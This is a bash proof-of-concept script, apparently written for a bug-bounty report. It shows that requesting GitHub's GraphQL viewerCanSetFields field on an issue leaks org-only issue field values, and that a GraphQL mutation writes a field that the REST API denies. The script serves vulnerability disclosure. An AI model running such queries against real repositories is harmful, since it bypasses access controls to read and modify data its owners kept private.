#!/usr/bin/env bash
set +e
API=https://api.github.com
ORG=tooforg
REPO=public-test-repo
ISSUE=167

gql() {
  printf '\n== %s ==\n' "$1"
  curl -s -H "Authorization: bearer $GH_TOKEN" -H 'Content-Type: application/json' \
    -X POST "$API/graphql" -d "{\"query\":\"$2\"${3:+,\"variables\":$3}}"
  printf '\n'
}

echo "========================================"
echo "  PoC: H1#3915326 viewerCanSetFields"
echo "========================================"

echo ""
echo "[Step 1] Identity: who is this token?"
gql "whoami" '{viewer{login databaseId}}'

echo ""
echo "[Step 2] Unprimed read (should be totalCount 0)"
gql "unprimed" "{repository(owner:\\\"$ORG\\\",name:\\\"$REPO\\\"){issue(number:$ISSUE){issueFieldValues(first:20){totalCount}}}}"

echo ""
echo "[Step 3] Primed read with viewerCanSetFields (should leak ORG_ONLY values)"
gql "primed" "{repository(owner:\\\"$ORG\\\",name:\\\"$REPO\\\"){issue(number:$ISSUE){viewerCanSetFields issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldDateValue{value field{name visibility}} ... on IssueFieldSingleSelectValue{name field{name visibility}}}}}}}"

echo ""
echo '[Step 4] D1on/D1off minimal pair'
gql "D1on" 'query(\$on:Boolean!){repository(owner:\"tooforg\",name:\"public-test-repo\"){issue(number:167){viewerCanSetFields @include(if:\$on) issueFieldValues(first:20){totalCount}}}}' '{"on":true}'
gql "D1off" 'query(\$on:Boolean!){repository(owner:\"tooforg\",name:\"public-test-repo\"){issue(number:167){viewerCanSetFields @include(if:\$on) issueFieldValues(first:20){totalCount}}}}' '{"on":false}'

echo ""
echo "[Step 5] Write Effort via GraphQL mutation (should succeed)"
gql "gql-write" "mutation{updateIssueFieldValue(input:{issueId:\\\"I_kwDORspX2c8AAAABLRgHCQ\\\",issueField:{fieldId:\\\"IFSS_kgDOAmmK6Q\\\",singleSelectOptionId:\\\"IFSSO_kgDOBDibMA\\\"}}){clientMutationId}}"

echo ""
echo "[Step 6] Write via REST (should return 403)"
printf '\n== rest-write-denied ==\n'
curl -s -D - -o /dev/null -w 'HTTP_STATUS:%{http_code}\n' \
  -X PUT -H "Authorization: bearer $GH_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  "$API/repos/$ORG/$REPO/issues/$ISSUE/issue-field-values"

echo ""
echo "========================================"
echo "  DONE -- screenshot the job log now"
echo "========================================"